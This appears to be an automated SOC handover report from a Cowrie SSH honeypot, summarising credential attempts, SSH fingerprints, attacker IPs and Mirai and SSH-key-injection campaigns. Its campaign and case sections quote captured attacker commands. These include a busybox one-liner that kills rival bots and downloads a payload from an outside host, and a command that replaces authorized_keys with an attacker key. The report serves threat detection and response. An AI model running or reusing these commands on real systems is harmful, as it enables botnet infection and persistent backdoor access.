# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-24 |
| **Generated At** | 2026-12-24T03:59:26Z |
| **Shift Time** | 03:59 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **118** |
| Confirmed Threats | **102** |
| False Positives Filtered | **16** (13.6%) |
| Unique Attacker IPs | **105** |
| Countries of Origin | **29** |
| High Severity Cases | **87** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **31** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **197** |
| Unique Credential Pairs | **176** |
| Unique Usernames | **11** |
| Unique Passwords | **174** |
| Successful Auth Pairs | **181** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 165 |
| `admin` | 12 |
| `pi` | 8 |
| `test` | 4 |
| `GET /admin/v2/clusters HTTP/1.1` | 2 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `abcd1234` | 6 |
| `vivo12345` | 6 |
| `Admin@1234` | 4 |
| `test` | 4 |
| `Host: 129.80.119.236:23` | 4 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `pi` | `abcd1234` | 6 |
| `admin` | `vivo12345` | 6 |
| `admin` | `Admin@1234` | 4 |
| `test` | `test` | 4 |
| `root` | `` | 2 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `root` | `qaz7654321` | `103.144.245.53` | 2026-12-24T00:00:22 |
| `root` | `grr0hXapf9U1` | `103.144.245.53` | 2026-12-24T00:00:23 |
| `pi` | `abcd1234` | `10.0.0.73` | 2026-12-24T00:00:55 |
| `root` | `` | `47.114.172.7` | 2026-12-24T00:06:50 |
| `pi` | `starfish` | `121.167.171.219` | 2026-12-24T00:07:17 |
| `pi` | `starfish` | `103.164.85.198` | 2026-12-24T00:07:22 |
| `root` | `pass3` | `111.42.183.124` | 2026-12-24T00:15:06 |
| `root` | `abc123456!` | `39.109.61.174` | 2026-12-24T00:15:06 |
| `root` | `STxAtHX7WqeF` | `39.109.61.174` | 2026-12-24T00:15:07 |
| `root` | `WdLkkFGd1amy` | `111.42.183.124` | 2026-12-24T00:15:07 |
| `root` | `Y6okjjzhR20LxKbuviER` | `47.237.104.71` | 2026-12-24T00:18:40 |
| `root` | `ejilmC9Pu5C7` | `47.237.104.71` | 2026-12-24T00:18:42 |
| `root` | `Tiankuo@2026` | `8.219.228.227` | 2026-12-24T00:24:15 |
| `root` | `3qHhN18Ir2Kl` | `8.219.228.227` | 2026-12-24T00:24:17 |
| `root` | `magento123` | `195.122.253.45` | 2026-12-24T00:25:48 |
| `root` | `n1yvcVvnj3Xa` | `195.122.253.45` | 2026-12-24T00:25:49 |
| `admin` | `Admin@1234` | `10.0.0.73` | 2026-12-24T00:25:59 |
| `root` | `minecraft@123` | `139.59.92.30` | 2026-12-24T00:27:54 |
| `root` | `aHwP3bG0OGnZ` | `139.59.92.30` | 2026-12-24T00:27:56 |
| `root` | `a8888888` | `103.195.236.35` | 2026-12-24T00:28:43 |
_… 161 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **118** |
| Sessions with Fingerprint | **10** |
| Unique HASSH Fingerprints | **10** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| OpenSSH | 71 |
| Go SSH scanner | 6 |
| Unknown | 4 |
| AsyncSSH (Python) | 1 |
| Perl Net::SSH | 1 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `f02b0c462905...` | libssh-based | 70 | 70 |
| `7d01d047ace6...` | Mirai/variant | 2 | 1 |
| `0a07365cc01f...` | Generic scanner | 2 | 1 |
| `d1c5d296d532...` | Modern SSH client | 1 | 1 |
| `8a32da6f7132...` | Generic scanner | 1 | 1 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `f02b0c462905...` | OpenSSH | 70 | 70 | libssh-based |
| `95420f9d932d...` | Unknown | 4 | 4 | — |
| `7d01d047ace6...` | Go SSH scanner | 2 | 1 | Mirai/variant |
| `0a07365cc01f...` | Go SSH scanner | 2 | 1 | Generic scanner |
| `d1c5d296d532...` | AsyncSSH (Python) | 1 | 1 | Modern SSH client |
| `8a32da6f7132...` | OpenSSH | 1 | 1 | Generic scanner |
| `3c0eaacec19b...` | Perl Net::SSH | 1 | 1 | Mirai/variant |
| `f555226df196...` | libssh | 1 | 1 | Mirai/variant |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **9** |
| Campaign Clusters | **3** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1105, T1083, T1140, T1489` |
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1082, T1105, T1059.004` |
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 1 | 1 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
sh
```
```
enable
```
```
system
```
```
shell
```
```
busybox sh -c 'for p in mirai sora mozi hajime tsunami gafgyt yakuza owari josho ECCHI; do   killall -9 $p 2>/dev/null; done; for d in /tmp /var/run /dev/shm /var/tmp; do   ls $d 2>/dev/null | while read f; do     [ -x "$d/$f" ] && rm -f "$d/$f" 2>/dev/null;   done; done; cd /tmp || cd /var/run || cd /dev/shm || cd /; wget -q -O su9wyp.sh http://168.220.248.106:9087/payload/a6i3khk75wgf/su9wyp.sh 2>/dev/null || curl -s -o su9wyp.sh http://168.220.248.106:9087/payload/a6i3khk75wgf/su9wyp.sh 2>/dev/null; chmo
```
Source IPs: `47.114.172.7`

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
echo SHELL_TEST
```
```
/bin/busybox TEST
```
```
cat /proc
```
```
./
```
Source IPs: `169.128.70.60`

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
Source IPs: `111.29.38.32`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **105** |
| Unique ASNs | **38** |
| High-Risk ASNs | **29** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS45102` | Alibaba (US) Technology Co., Ltd. | 30 | HIGH |
| `AS0` |  | 13 | HIGH |
| `AS14061` | DigitalOcean, LLC | 7 | HIGH |
| `AS31898` | Oracle Corporation | 6 | HIGH |
| `AS25369` | Hydra Communications Ltd | 6 | HIGH |
| `AS37963` | Hangzhou Alibaba Advertising Co.,Ltd. | 4 | MEDIUM |
| `AS213412` | ONYPHE SAS | 3 | LOW |
| `AS45090` | Shenzhen Tencent Computer Systems Company Limited | 3 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (84)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-7f0bafbd81e7

| Field | Detail |
|---|---|
| **Source IP** | `103.144.245[.]53` |
| **First Seen** | 2026-12-24 00:00 |
| **Last Seen** | 2026-12-24 00:00 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:00:22` | `cowrie.session.connect` |
| `2026-12-24 00:00:22` | `cowrie.client.version` |
| `2026-12-24 00:00:22` | `cowrie.client.kex` |
| `2026-12-24 00:00:22` | `cowrie.login.success` |
| `2026-12-24 00:00:23` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.144.245[.]53` to AbuseIPDB if not already reported
- [ ] Block `103.144.245[.]53` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-31e6a11f6ded

| Field | Detail |
|---|---|
| **Source IP** | `47.114.172[.]7` |
| **First Seen** | 2026-12-24 00:06 |
| **Last Seen** | 2026-12-24 00:06 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh, enable, system, shell, busybox sh -c 'for p in mirai sora mozi hajime tsunami gafgyt yakuza owari josho ECCHI; do   killall -9 $p 2>/dev/null; done; for d in /tmp /var/run /dev/shm /var/tmp; do   ls $d 2>/dev/null | while read f; do     [ -x "$d/$f" ] && rm -f "$d/$f" 2>/dev/null;   done; done; cd /tmp || cd /var/run || cd /dev/shm || cd /; wget -q -O su9wyp.sh hxxp://168.220.248[.]106:9087/payload/a6i3khk75wgf/su9wyp.sh 2>/dev/null || curl -s -o su9wyp.sh hxxp://168.220.248[.]106:9087/payload/a6i3khk75wgf/su9wyp.sh 2>/dev/null; chmo` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1105 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:06:48` | `cowrie.session.connect` |
| `2026-12-24 00:06:50` | `cowrie.login.success` |
| `2026-12-24 00:06:50` | `cowrie.session.params` |
| `2026-12-24 00:06:51` | `cowrie.command.input` |
| `2026-12-24 00:06:51` | `cowrie.command.input` |
| `2026-12-24 00:06:51` | `cowrie.command.failed` |
| `2026-12-24 00:06:51` | `cowrie.command.input` |
| `2026-12-24 00:06:51` | `cowrie.command.failed` |
| `2026-12-24 00:06:51` | `cowrie.command.input` |
| `2026-12-24 00:06:51` | `cowrie.command.failed` |
| `2026-12-24 00:06:51` | `cowrie.command.input` |
| `2026-12-24 00:06:51` | `cowrie.command.success` |
| `2026-12-24 00:06:51` | `cowrie.command.input` |
| `2026-12-24 00:06:51` | `cowrie.command.failed` |
| `2026-12-24 00:06:51` | `cowrie.command.failed` |
| … | _3 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `47.114.172[.]7` to AbuseIPDB if not already reported
- [ ] Block `47.114.172[.]7` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a88e0a673251

| Field | Detail |
|---|---|
| **Source IP** | `111.42.183[.]124` |
| **First Seen** | 2026-12-24 00:15 |
| **Last Seen** | 2026-12-24 00:20 |
| **Session Duration** | 301s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:15:04` | `cowrie.session.connect` |
| `2026-12-24 00:15:04` | `cowrie.client.version` |
| `2026-12-24 00:15:04` | `cowrie.client.kex` |
| `2026-12-24 00:15:06` | `cowrie.login.success` |
| `2026-12-24 00:20:06` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `111.42.183[.]124` to AbuseIPDB if not already reported
- [ ] Block `111.42.183[.]124` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e106af08927b

| Field | Detail |
|---|---|
| **Source IP** | `39.109.61[.]174` |
| **First Seen** | 2026-12-24 00:15 |
| **Last Seen** | 2026-12-24 00:15 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:15:05` | `cowrie.session.connect` |
| `2026-12-24 00:15:05` | `cowrie.client.version` |
| `2026-12-24 00:15:05` | `cowrie.client.kex` |
| `2026-12-24 00:15:06` | `cowrie.login.success` |
| `2026-12-24 00:15:08` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `39.109.61[.]174` to AbuseIPDB if not already reported
- [ ] Block `39.109.61[.]174` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-cba896573633

| Field | Detail |
|---|---|
| **Source IP** | `47.237.104[.]71` |
| **First Seen** | 2026-12-24 00:18 |
| **Last Seen** | 2026-12-24 00:18 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:18:39` | `cowrie.session.connect` |
| `2026-12-24 00:18:39` | `cowrie.client.version` |
| `2026-12-24 00:18:39` | `cowrie.client.kex` |
| `2026-12-24 00:18:40` | `cowrie.login.success` |
| `2026-12-24 00:18:42` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.237.104[.]71` to AbuseIPDB if not already reported
- [ ] Block `47.237.104[.]71` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-f0a620f49631

| Field | Detail |
|---|---|
| **Source IP** | `8.219.228[.]227` |
| **First Seen** | 2026-12-24 00:24 |
| **Last Seen** | 2026-12-24 00:24 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:24:14` | `cowrie.session.connect` |
| `2026-12-24 00:24:14` | `cowrie.client.version` |
| `2026-12-24 00:24:14` | `cowrie.client.kex` |
| `2026-12-24 00:24:15` | `cowrie.login.success` |
| `2026-12-24 00:24:17` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `8.219.228[.]227` to AbuseIPDB if not already reported
- [ ] Block `8.219.228[.]227` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-6d3cdfa3f8a6

| Field | Detail |
|---|---|
| **Source IP** | `195.122.253[.]45` |
| **First Seen** | 2026-12-24 00:25 |
| **Last Seen** | 2026-12-24 00:25 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:25:47` | `cowrie.session.connect` |
| `2026-12-24 00:25:47` | `cowrie.client.version` |
| `2026-12-24 00:25:47` | `cowrie.client.kex` |
| `2026-12-24 00:25:48` | `cowrie.login.success` |
| `2026-12-24 00:25:49` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `195.122.253[.]45` to AbuseIPDB if not already reported
- [ ] Block `195.122.253[.]45` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-38eac9404ca2

| Field | Detail |
|---|---|
| **Source IP** | `139.59.92[.]30` |
| **First Seen** | 2026-12-24 00:27 |
| **Last Seen** | 2026-12-24 00:27 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:27:53` | `cowrie.session.connect` |
| `2026-12-24 00:27:53` | `cowrie.client.version` |
| `2026-12-24 00:27:53` | `cowrie.client.kex` |
| `2026-12-24 00:27:54` | `cowrie.login.success` |
| `2026-12-24 00:27:56` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `139.59.92[.]30` to AbuseIPDB if not already reported
- [ ] Block `139.59.92[.]30` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-5929a9ae48a3

| Field | Detail |
|---|---|
| **Source IP** | `103.195.236[.]35` |
| **First Seen** | 2026-12-24 00:28 |
| **Last Seen** | 2026-12-24 00:28 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:28:41` | `cowrie.session.connect` |
| `2026-12-24 00:28:41` | `cowrie.client.version` |
| `2026-12-24 00:28:42` | `cowrie.client.kex` |
| `2026-12-24 00:28:43` | `cowrie.login.success` |
| `2026-12-24 00:28:45` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.195.236[.]35` to AbuseIPDB if not already reported
- [ ] Block `103.195.236[.]35` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-927d90ac4609

| Field | Detail |
|---|---|
| **Source IP** | `129.121.143[.]33` |
| **First Seen** | 2026-12-24 00:30 |
| **Last Seen** | 2026-12-24 00:30 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:30:51` | `cowrie.session.connect` |
| `2026-12-24 00:30:51` | `cowrie.client.version` |
| `2026-12-24 00:30:51` | `cowrie.client.kex` |
| `2026-12-24 00:30:51` | `cowrie.login.success` |
| `2026-12-24 00:30:51` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `129.121.143[.]33` to AbuseIPDB if not already reported
- [ ] Block `129.121.143[.]33` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2bc32ea20c5b

| Field | Detail |
|---|---|
| **Source IP** | `8.222.238[.]80` |
| **First Seen** | 2026-12-24 00:31 |
| **Last Seen** | 2026-12-24 00:31 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:31:49` | `cowrie.session.connect` |
| `2026-12-24 00:31:49` | `cowrie.client.version` |
| `2026-12-24 00:31:49` | `cowrie.client.kex` |
| `2026-12-24 00:31:50` | `cowrie.login.success` |
| `2026-12-24 00:31:52` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `8.222.238[.]80` to AbuseIPDB if not already reported
- [ ] Block `8.222.238[.]80` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-fc7087cf710a

| Field | Detail |
|---|---|
| **Source IP** | `77.90.185[.]29` |
| **First Seen** | 2026-12-24 00:33 |
| **Last Seen** | 2026-12-24 00:33 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:33:01` | `cowrie.session.connect` |
| `2026-12-24 00:33:01` | `cowrie.client.version` |
| `2026-12-24 00:33:01` | `cowrie.client.kex` |
| `2026-12-24 00:33:01` | `cowrie.login.success` |
| `2026-12-24 00:33:02` | `cowrie.direct-tcpip.request` |
| `2026-12-24 00:33:02` | `cowrie.direct-tcpip.ja4` |
| `2026-12-24 00:33:02` | `cowrie.direct-tcpip.data` |
| `2026-12-24 00:33:02` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.90.185[.]29` to AbuseIPDB if not already reported
- [ ] Block `77.90.185[.]29` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-6b8a80c2e34d

| Field | Detail |
|---|---|
| **Source IP** | `47.242.187[.]81` |
| **First Seen** | 2026-12-24 00:33 |
| **Last Seen** | 2026-12-24 00:33 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:33:21` | `cowrie.session.connect` |
| `2026-12-24 00:33:21` | `cowrie.client.version` |
| `2026-12-24 00:33:21` | `cowrie.client.kex` |
| `2026-12-24 00:33:22` | `cowrie.login.success` |
| `2026-12-24 00:33:24` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.242.187[.]81` to AbuseIPDB if not already reported
- [ ] Block `47.242.187[.]81` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-42a5af4be58a

| Field | Detail |
|---|---|
| **Source IP** | `186.64.123[.]242` |
| **First Seen** | 2026-12-24 00:33 |
| **Last Seen** | 2026-12-24 00:33 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:33:57` | `cowrie.session.connect` |
| `2026-12-24 00:33:57` | `cowrie.client.version` |
| `2026-12-24 00:33:57` | `cowrie.client.kex` |
| `2026-12-24 00:33:58` | `cowrie.login.success` |
| `2026-12-24 00:33:59` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `186.64.123[.]242` to AbuseIPDB if not already reported
- [ ] Block `186.64.123[.]242` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-62e07dee35ad

| Field | Detail |
|---|---|
| **Source IP** | `66.116.224[.]33` |
| **First Seen** | 2026-12-24 00:34 |
| **Last Seen** | 2026-12-24 00:34 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:34:06` | `cowrie.session.connect` |
| `2026-12-24 00:34:06` | `cowrie.client.version` |
| `2026-12-24 00:34:06` | `cowrie.client.kex` |
| `2026-12-24 00:34:07` | `cowrie.login.success` |
| `2026-12-24 00:34:09` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `66.116.224[.]33` to AbuseIPDB if not already reported
- [ ] Block `66.116.224[.]33` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9f4f14d48997

| Field | Detail |
|---|---|
| **Source IP** | `8.219.220[.]118` |
| **First Seen** | 2026-12-24 00:34 |
| **Last Seen** | 2026-12-24 00:34 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:34:16` | `cowrie.session.connect` |
| `2026-12-24 00:34:16` | `cowrie.client.version` |
| `2026-12-24 00:34:16` | `cowrie.client.kex` |
| `2026-12-24 00:34:17` | `cowrie.login.success` |
| `2026-12-24 00:34:19` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `8.219.220[.]118` to AbuseIPDB if not already reported
- [ ] Block `8.219.220[.]118` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a7d3089023d0

| Field | Detail |
|---|---|
| **Source IP** | `47.79.227[.]191` |
| **First Seen** | 2026-12-24 00:34 |
| **Last Seen** | 2026-12-24 00:34 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:34:50` | `cowrie.session.connect` |
| `2026-12-24 00:34:50` | `cowrie.client.version` |
| `2026-12-24 00:34:50` | `cowrie.client.kex` |
| `2026-12-24 00:34:51` | `cowrie.login.success` |
| `2026-12-24 00:34:53` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.79.227[.]191` to AbuseIPDB if not already reported
- [ ] Block `47.79.227[.]191` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-4381217deebd

| Field | Detail |
|---|---|
| **Source IP** | `81.68.238[.]92` |
| **First Seen** | 2026-12-24 00:36 |
| **Last Seen** | 2026-12-24 00:36 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:36:17` | `cowrie.session.connect` |
| `2026-12-24 00:36:17` | `cowrie.client.version` |
| `2026-12-24 00:36:17` | `cowrie.client.kex` |
| `2026-12-24 00:36:18` | `cowrie.login.success` |
| `2026-12-24 00:36:20` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `81.68.238[.]92` to AbuseIPDB if not already reported
- [ ] Block `81.68.238[.]92` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-90279bc791e5

| Field | Detail |
|---|---|
| **Source IP** | `196.204.23[.]10` |
| **First Seen** | 2026-12-24 00:36 |
| **Last Seen** | 2026-12-24 00:36 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:36:24` | `cowrie.session.connect` |
| `2026-12-24 00:36:24` | `cowrie.client.version` |
| `2026-12-24 00:36:25` | `cowrie.client.kex` |
| `2026-12-24 00:36:25` | `cowrie.login.success` |
| `2026-12-24 00:36:26` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `196.204.23[.]10` to AbuseIPDB if not already reported
- [ ] Block `196.204.23[.]10` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-f30eed0fad0d

| Field | Detail |
|---|---|
| **Source IP** | `8.220.243[.]12` |
| **First Seen** | 2026-12-24 00:37 |
| **Last Seen** | 2026-12-24 00:37 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:37:01` | `cowrie.session.connect` |
| `2026-12-24 00:37:01` | `cowrie.client.version` |
| `2026-12-24 00:37:01` | `cowrie.client.kex` |
| `2026-12-24 00:37:02` | `cowrie.login.success` |
| `2026-12-24 00:37:04` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `8.220.243[.]12` to AbuseIPDB if not already reported
- [ ] Block `8.220.243[.]12` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2813d1f64783

| Field | Detail |
|---|---|
| **Source IP** | `47.253.223[.]161` |
| **First Seen** | 2026-12-24 00:39 |
| **Last Seen** | 2026-12-24 00:39 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:39:46` | `cowrie.session.connect` |
| `2026-12-24 00:39:46` | `cowrie.client.version` |
| `2026-12-24 00:39:46` | `cowrie.client.kex` |
| `2026-12-24 00:39:46` | `cowrie.login.success` |
| `2026-12-24 00:39:46` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.253.223[.]161` to AbuseIPDB if not already reported
- [ ] Block `47.253.223[.]161` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e25e9c719d75

| Field | Detail |
|---|---|
| **Source IP** | `8.222.204[.]123` |
| **First Seen** | 2026-12-24 00:40 |
| **Last Seen** | 2026-12-24 00:40 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-24 00:40:55` | `cowrie.session.connect` |
| `2026-12-24 00:40:55` | `cowrie.client.version` |
| `2026-12-24 00:40:56` | `cowrie.client.kex` |
